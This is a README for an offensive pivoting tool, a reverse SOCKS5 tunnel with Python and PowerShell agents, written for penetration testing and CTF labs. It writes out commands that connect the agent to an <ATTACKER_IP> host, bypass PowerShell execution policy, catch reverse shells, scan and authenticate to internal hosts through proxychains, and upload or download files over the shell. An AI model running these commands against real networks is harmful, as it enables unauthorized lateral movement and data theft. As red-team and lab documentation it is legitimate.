# reverse-socks-pivot

**A single-file reverse SOCKS5 pivot in pure Python 3 stdlib — a dependency-free Ligolo-ng / chisel replacement — with a matching pure-PowerShell agent for Windows hosts that have no Python.**

```
┌─ attacker ─┐         ┌─ pivot host ─┐         ┌─ internal net ─┐
│  pivot.py  │◄════════│   pivot.py   │────────▶│   DC / hosts   │
│  server    │ reverse │    agent     │  LAN    │  you can't     │
│  SOCKS5    │ tunnel  │ (dials OUT)  │         │  reach direct  │
└────────────┘         └──────────────┘         └────────────────┘
      ▲
  proxychains4 / curl --socks5 / any TCP tool
```

## Why

Ligolo-ng needs a TUN/TAP driver and admin rights on the pivot host; when it breaks mid-engagement you're left with nothing. This is one file of Python 3 **standard library** — no pip, no driver, no admin — that runs anywhere Python runs (Linux, Windows, macOS). The agent **connects out** (reverse), so it survives NAT and egress firewalls that kill a bind-style listener. For Windows boxes with no Python, [`pivot.ps1`](pivot.ps1) speaks the exact same wire protocol.

## Features

- **Forward SOCKS5** — reach into an internal network from your attack box through `proxychains4`, `curl --socks5-hostname`, or any SOCKS-aware tool.
- **Reverse port-forward** (`--revport`) — catch shells *from* hosts that can't reach you directly; they land in your `nc`.
- **Built-in interactive shell** (`shell` mode) with evil-winrm-style `upload` / `download` over the same tunnel — no second channel needed.
- **Interoperable agents** — Python agent *or* PowerShell agent against the same server.
- **No-file deploy** — paste it straight into a shell, or `IEX` the PowerShell agent from your HTTP server.
- **Zero dependencies.** `pivot.py` imports only `argparse, socket, struct, sys, threading, time`.

> ⚠️ For authorized security testing, CTFs, and lab/exam practice only. Use it solely on systems you own or are explicitly permitted to test.

## Quick start

**1. On your attack box — start the server:**
```bash
python3 pivot.py server --port 9001 --socks-port 1080
```

**2. On the pivot host (where you already have a shell) — run the agent:**
```bash
# Linux / Windows with Python
python3 pivot.py agent --connect <ATTACKER_IP>:9001

# Windows without Python
powershell -ep bypass -File pivot.ps1 -Server <ATTACKER_IP> -Port 9001
```

**3. Back on the attack box — use the tunnel** (last line of `/etc/proxychains4.conf` = `socks5 127.0.0.1 1080`):
```bash
proxychains4 nmap -sT -Pn -p 445,3389,5985 <INTERNAL_HOST>
curl --socks5-hostname 127.0.0.1:1080 http://<INTERNAL_HOST>/
proxychains4 nxc smb <INTERNAL_HOST> -u user -p pass
```

The full playbook — forward access, reverse shells, file transfer, an all-Windows chain, and troubleshooting — is in **[RUNBOOK.md](RUNBOOK.md)**.

> SOCKS5 is TCP-only, so nmap must use `-sT` (connect scan); `-sS`/SYN and ICMP won't traverse the tunnel. Same limitation as Ligolo and chisel.

## Interactive shell with file transfer

```bash
python3 pivot.py shell --listen 4444      # on the attack box, instead of nc -lvnp 4444
```
Once a shell connects:
```
upload /usr/share/windows-binaries/nc.exe C:\Temp\nc.exe
download C:\Users\Admin\Desktop\proof.txt
```
`upload`/`download` base64-chunk the file through the existing shell channel, so you get evil-winrm-style transfers over a plain reverse shell.

## How it works

A length-prefixed binary protocol multiplexes many TCP streams over one reverse connection:

```
handshake : PVT1\x00
frame     : [type:1][stream_id:4 BE][len:4 BE][payload]
  CONNECT 0x01  server→agent   open a stream to addr:port (SOCKS5-style)
  OK      0x02  agent→server   connect result
  DATA    0x03  both           raw bytes
  CLOSE   0x04  both           stream closed
  RCONNECT 0x05 agent→server   reverse: a client hit the agent's listener
```
The server runs a SOCKS5 front end; each SOCKS session becomes a stream the agent dials on the far side. `--revport` flips one stream around so the agent *listens* and relays inbound connections back to the server. See [`pivot.py`](pivot.py) — it's commented throughout.

## Reproducible demo lab

[`demo/lab.sh`](demo/lab.sh) spins up a four-container Docker topology (attacker → external-host → internal-pc → isolated-db, across three isolated networks) and drives a **double pivot** through it; [`demo/pivotcheck.py`](demo/pivotcheck.py) proves each hop (a direct connect must fail, single-pivot reaches net 2, double-pivot reaches net 3).

```bash
cd demo && ./lab.sh start && ./lab.sh test
```

## Files

| File | Purpose |
|---|---|
| [`pivot.py`](pivot.py) | Python agent + server (Linux / Windows / macOS) |
| [`pivot.ps1`](pivot.ps1) | PowerShell agent (Windows-only, forward SOCKS) |
| [`RUNBOOK.md`](RUNBOOK.md) | Full operator playbook |
| [`demo/`](demo/) | Reproducible double-pivot Docker lab + tunnel verifier |

## Author

Built by [**@Alh1nai**](https://github.com/Alh1nai).

## License

MIT
